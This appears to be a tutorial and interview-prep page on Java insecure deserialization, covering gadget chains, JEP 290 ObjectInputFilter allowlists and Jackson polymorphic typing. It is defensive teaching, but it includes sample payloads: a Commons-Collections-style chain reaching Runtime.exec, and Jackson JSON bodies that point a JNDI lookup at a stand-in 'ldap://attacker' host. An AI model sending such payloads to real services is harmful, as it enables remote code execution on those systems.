# Insecure Deserialization

## The intuition

When you parse JSON into a `record Order(String id, BigDecimal total)`, **you** decide which
class gets created and **you** decide what its fields mean. Native Java deserialization works
the other way round. The bytes say "create a `java.util.HashMap`, whose key is a
`com.lib.LookupKey`, whose field is a `ChainedTransformer`...", and `ObjectInputStream`
does exactly that, for any `Serializable` class it can find on the classpath.

Building an object also means running code. For every class in the graph the stream:

1. resolves the class named in the stream (`resolveClass`),
2. allocates an instance **without calling its constructor** (it calls the no-arg
   constructor of the first non-serializable superclass instead),
3. restores the fields and calls the class's own **`readObject`**, if it has one, then
   `readResolve`, then any registered validations.

`readObject` is ordinary Java. JDK classes have it too, and they have to call methods on
the objects they contain to do their job: `HashMap.readObject` calls `key.hashCode()` for
every key so it can rebuild its buckets, `PriorityQueue.readObject` calls the comparator,
and so on. **All of this happens inside `ois.readObject()`, before that call returns** and
before your next line can look at the result.

```mermaid
sequenceDiagram
    participant App as Your code
    participant OIS as ObjectInputStream
    participant HM as HashMap.readObject
    participant K as LookupKey (library)
    participant T as Transformer chain
    App->>OIS: readObject()
    OIS->>OIS: resolveClass("java.util.HashMap")
    OIS->>HM: readObject(stream)
    HM->>K: key.hashCode()
    K->>T: factory.transform(seed)
    T->>T: Runtime.getRuntime().exec("calc")
    T-->>OIS: (the command already ran)
    OIS-->>App: HashMap
    App->>App: (Invoice) result  → ClassCastException, too late
```

## The gadget chain

An attacker cannot upload a class. They don't need to. Your classpath already holds
thousands of `Serializable` classes from the JDK, Spring, Commons Collections, Groovy,
Hibernate and so on. A **gadget** is one of those classes whose method, called during
deserialization, calls a method on one of its fields. The attacker picks the field values,
so they pick what gets called next. A **gadget chain** wires gadgets together so that a
method the JDK calls *anyway* leads, step by step, to a **sink**: `Runtime.exec`, loading
bytecode, a JNDI lookup, writing a file.

The classic simple chain (the shape of Commons Collections "CC6"), which the examples
reproduce with toy classes:

| Step | Who calls it | Why |
|---|---|---|
| `HashMap.readObject()` | `ObjectInputStream` | the bytes said "HashMap" |
| `key.hashCode()` | `HashMap.readObject` | it must re-hash keys to rebuild the table |
| `LookupKey.hashCode()` → `factory.transform(seed)` | library code | a lazy cache key computes its value |
| `ChainedTransformer.transform()` | `LookupKey` | it feeds each result to the next transformer |
| `ConstantTransformer` → `"java.lang.Runtime"` | chain | a fixed starting value |
| `InvokerTransformer("getRuntime")`, then `("exec", "calc")` | chain | calls a method **by name** via reflection |

Not one line of your application code is involved. The vulnerability is the *combination*
of "we deserialize untrusted bytes" and "some library on our classpath has a convenient
gadget". Tools like **ysoserial** ship ready-made chains for dozens of libraries, and
updating Commons Collections only removes one chain.

## Why the cast does not help

```java
Invoice invoice = (Invoice) ois.readObject();   // "we only accept invoices"
```

The cast runs **after** `readObject()` has built the entire graph. By then the gadget has
already run, and the `ClassCastException` only shows up in the log. The same applies to
`instanceof` checks, Bean Validation of the result, and wrapping the call in `try/catch`.
**Any check on the returned object is too late.** The check has to happen while classes are
being resolved.

## ObjectInputFilter: deciding before instantiation

JEP 290 (Java 9, backported to 8u121) added `java.io.ObjectInputFilter`. The stream calls
the filter **for every class it resolves, every array, and every object reference, before
creating the instance**, passing a `FilterInfo` with `serialClass()`, `arrayLength()`,
`depth()`, `references()` and `streamBytes()`. The filter answers:

- `ALLOWED`: go ahead;
- `REJECTED`: the stream throws `InvalidClassException`, and nothing of that class is
  created;
- `UNDECIDED`: "not my call". **For a stream filter with nothing behind it, UNDECIDED means
  allowed.** That is why a denylist that does not end in `!*` lets every unknown class
  through.

```mermaid
flowchart TD
    A["stream names a class / array / reference"] --> B{"limits OK? maxdepth, maxarray, maxrefs, maxbytes"}
    B -->|no| R["REJECTED → InvalidClassException"]
    B -->|yes| C{"pattern rules, left to right: first match wins"}
    C -->|"matches 'com.shop.Invoice'"| OK["ALLOWED → instantiate, call readObject"]
    C -->|"matches '!...' or the final '!*'"| R
    C -->|no rule matched| U["UNDECIDED → the stream lets it through"]
```

Setting it up:

```java
// per stream (most precise)
ObjectInputFilter filter = ObjectInputFilter.Config.createFilter(
        "maxdepth=10;maxarray=10000;maxbytes=65536;com.shop.Invoice;com.shop.LineItem;java.util.ArrayList;!*");
ois.setObjectInputFilter(filter);

// JVM-wide, for streams that set nothing themselves (third-party code, RMI, JMX)
//   -Djdk.serialFilter=maxdepth=10;com.shop.**;java.base/*;!*
// or the same key in $JAVA_HOME/conf/security/java.security
```

Pattern syntax: `com.shop.Invoice` is one class, `com.shop.*` one package,
`com.shop.**` a package and its subpackages, `java.base/*` a module, a leading `!` rejects,
and `maxdepth=`/`maxrefs=`/`maxbytes=`/`maxarray=` set limits. For arrays the element type
is matched. Java 17 (JEP 415) added a **filter factory**
(`ObjectInputFilter.Config.setSerialFilterFactory`, `-Djdk.serialFilterFactory`) so that a
library context can merge its own filter with the global one, plus helpers such as
`ObjectInputFilter.allowFilter(...)`, `merge(...)` and `rejectUndecidedClass(...)`.

Rules that matter in an interview:

- **Allowlist, end with `!*`.** A denylist describes yesterday's attacks. When
  `InvokerTransformer` got blocked, Commons Collections 3 reached the same sink through
  `InstantiateTransformer` and `TrAXFilter`.
- **Add limits.** Allowlisted classes can still be abused for denial of service: a huge
  declared array length, a deep graph that overflows the stack, nested `HashSet`s that make
  `hashCode` exponential.
- An allowlist of `java.util.*` is not an allowlist. `HashMap` is the entry point of the
  classic chain.
- Before JEP 290 the trick was a **look-ahead `ObjectInputStream`** that overrides
  `resolveClass` (Apache Commons IO `ValidatingObjectInputStream`). It is the same idea,
  just without the limits.

## Jackson: the same hole when the JSON names a class

Plain `mapper.readValue(json, Order.class)` is safe from this class of attack. The target
type comes from your code, and Jackson only calls setters of classes reachable from it.
The hole opens when **polymorphic typing lets the JSON choose the class**:

```java
// 1. Default typing: every non-final property gets a class name in the JSON
mapper.activateDefaultTyping(LaissezFaireSubTypeValidator.instance, DefaultTyping.NON_FINAL);
//    (the older enableDefaultTyping() is deprecated for exactly this reason)
// {"details": ["com.zaxxer.hikari.HikariConfig", {"metricRegistry": "ldap://attacker/x"}]}

// 2. Per-property, by class name
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)        // also Id.MINIMAL_CLASS
Object details;                                   // or Serializable, Comparable...
// {"details": {"@class": "com.zaxxer.hikari.HikariConfig", "metricRegistry": "ldap://..."}}
```

Jackson then calls `Class.forName` on the attacker's string, instantiates the class and
calls its **setters** in document order. The gadgets here are setters with side effects.
`JdbcRowSetImpl.setAutoCommit` connects to `dataSourceName`, which means a JNDI lookup.
`HikariConfig.setMetricRegistry(String)` does a JNDI lookup (CVE-2019-14540). Others load a
remote Spring XML context or open a connection. A JNDI lookup to an attacker-controlled LDAP
server is the same primitive Log4Shell abused. Newer JDKs no longer load remote classes from
it by default (8u191+), but local "factory" gadgets still turn it into code execution.

jackson-databind ships a **built-in denylist** (`SubTypeValidator`) of known gadget classes.
The steady stream of jackson-databind CVEs in 2017–2020 was mostly that list growing by one
more class each time. It is the same denylist race as above.

The safe options, best first:

```java
// a) Logical names from a closed table: the JSON never names a class
@JsonTypeInfo(use = JsonTypeInfo.Id.NAME, property = "type")
@JsonSubTypes({
    @JsonSubTypes.Type(value = CardPayment.class, name = "card"),
    @JsonSubTypes.Type(value = SbpPayment.class,  name = "sbp")})
interface Payment {}

// b) If class names are unavoidable: an allowlisting validator
PolymorphicTypeValidator ptv = BasicPolymorphicTypeValidator.builder()
        .allowIfSubType("com.shop.dto.")
        .build();
mapper.activateDefaultTyping(ptv, DefaultTyping.NON_FINAL);

// c) At least a narrow base type: the class must be a subtype of Payment
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS) Payment details;  // safe only while no gadget implements Payment
```

With `Id.NAME`, `"com.zaxxer.hikari.HikariConfig"` is just an unknown type id. Jackson
looks it up in the table and fails, without ever turning it into a `Class`. The validator in
(b) checks the **name** before the class is loaded.

The same applies to any format that can name types: XStream, SnakeYAML before 2.0
(`new Yaml().load(...)` could construct any class, CVE-2022-1471), `XMLDecoder`, fastjson
`autoType`, and Kryo without required registration.

## 60-second interview answer

> Java deserialization lets the *input* choose which classes to instantiate, and
> instantiating them runs code: each class's `readObject`/`readResolve`, plus whatever JDK
> classes call while rebuilding themselves, such as `HashMap.readObject` calling
> `hashCode()` on every key. An attacker can't send code, but they can send a graph of
> classes already on the classpath, called gadgets, wired so those calls lead to a sink like
> `Runtime.exec` or a JNDI lookup. That is a gadget chain, the Commons Collections exploits
> being the classic example. It all runs inside `readObject()`, so casting the result is too
> late. The fix is to decide *before* instantiation: an `ObjectInputFilter` (JEP 290), set
> per stream or globally via `jdk.serialFilter`, as an allowlist ending in `!*` and with
> `maxdepth`/`maxarray`/`maxbytes` limits. A denylist only blocks known gadgets. Jackson has
> the same problem with default typing or `@JsonTypeInfo(use = CLASS)` on a broad type like
> `Object`: setters of an attacker-chosen class run, for example a JNDI lookup. The fix there
> is `Id.NAME` with `@JsonSubTypes`, or a `PolymorphicTypeValidator` allowlist. Best of all,
> don't accept native serialization across a trust boundary; use JSON or Protobuf into
> concrete DTOs.

## Where it shows up in production

- **Endpoints that take serialized objects without saying so**: RMI and JMX, JMS
  `ObjectMessage`, the old Spring `HttpInvoker` (removed in Spring 6), Java serialization in
  caches and sessions, objects in cookies or hidden form fields, and custom binary
  protocols. Look for `AC ED 00 05` in the traffic, `rO0AB` in base64, and
  `application/x-java-serialized-object`.
- **The 2015 Commons Collections wave** hit WebLogic, WebSphere, JBoss and Jenkins. None of
  them had a bug in their own code; a gadget library was simply on their classpath.
- **Data you trust today but did not write**: a Redis cache or a message queue that another
  team (or an attacker with access to it) can write into. Deserialization turns write access
  to the store into code execution on every reader.
- Deserialization is one of the [OWASP Top 10](topic:owasp-top-ten) risks ("Software and
  Data Integrity Failures"). In nature it is a cousin of [injection](topic:injection-attacks):
  data that the interpreter (here, the object graph builder) treats as instructions. It is
  also related to [mass assignment](topic:mass-assignment-data-exposure), where the client
  chooses which fields are set rather than which classes are created.

## Common misconceptions and traps

- **"Our classes don't have `readObject`, so nothing runs."** The JDK's classes do
  (`HashMap`, `PriorityQueue`, `BadAttributeValueExpException`...), and so do library
  classes. The attacker picks the classes, not you. See how
  [`hashCode` contracts](topic:equals-hashcode-contract) are exactly what a
  [HashMap](topic:hashmap) relies on when it is rebuilt.
- **"We check the type after reading."** That is too late, as shown above.
- **"We updated Commons Collections."** That removes one chain. There are others for Spring,
  Groovy, Hibernate, ROME, C3P0, Click, the JDK itself (`JDK7u21`), and more.
- **"A denylist filter is fine."** It is not, unless it ends in `!*`, at which point it has
  become an allowlist.
- **"The constructor validates the invariants."** The constructor is not called. Validate in
  `readObject` (with defensive copies of mutable fields) or use the serialization proxy
  pattern (`writeReplace`/`readResolve`). Exception: **records** are deserialized through
  their canonical constructor, so its validation does run.
- **"Jackson is safe, it's just JSON."** Plain Jackson is. Default typing and class-name
  type ids are not.
- **"It needs a remote codebase; modern JDKs block that."** That only applies to the
  JNDI/LDAP remote class-loading path. Gadget chains made of local classes need no network
  at all.
- **"`transient` fields / `serialVersionUID` protect us."** They control compatibility and
  what *you* write. The attacker writes their own stream.

## Practice notes

The lab uses a **real** `ObjectInputStream`, real `readObject` calls made by the JDK, and a
real JDK pattern filter. The gadget classes are toys with the shape of the Commons
Collections chain, and their sinks only record what would have run. The Jackson half is a
small faithful simulation (type id → validator → subtype check → built-in denylist →
setters in order), because Jackson is not on the sandbox classpath. Try changing the filter
pattern in example 4 to `java.**;visual.**;!*` and watch an "allowlist" that names whole
packages let the chain through.
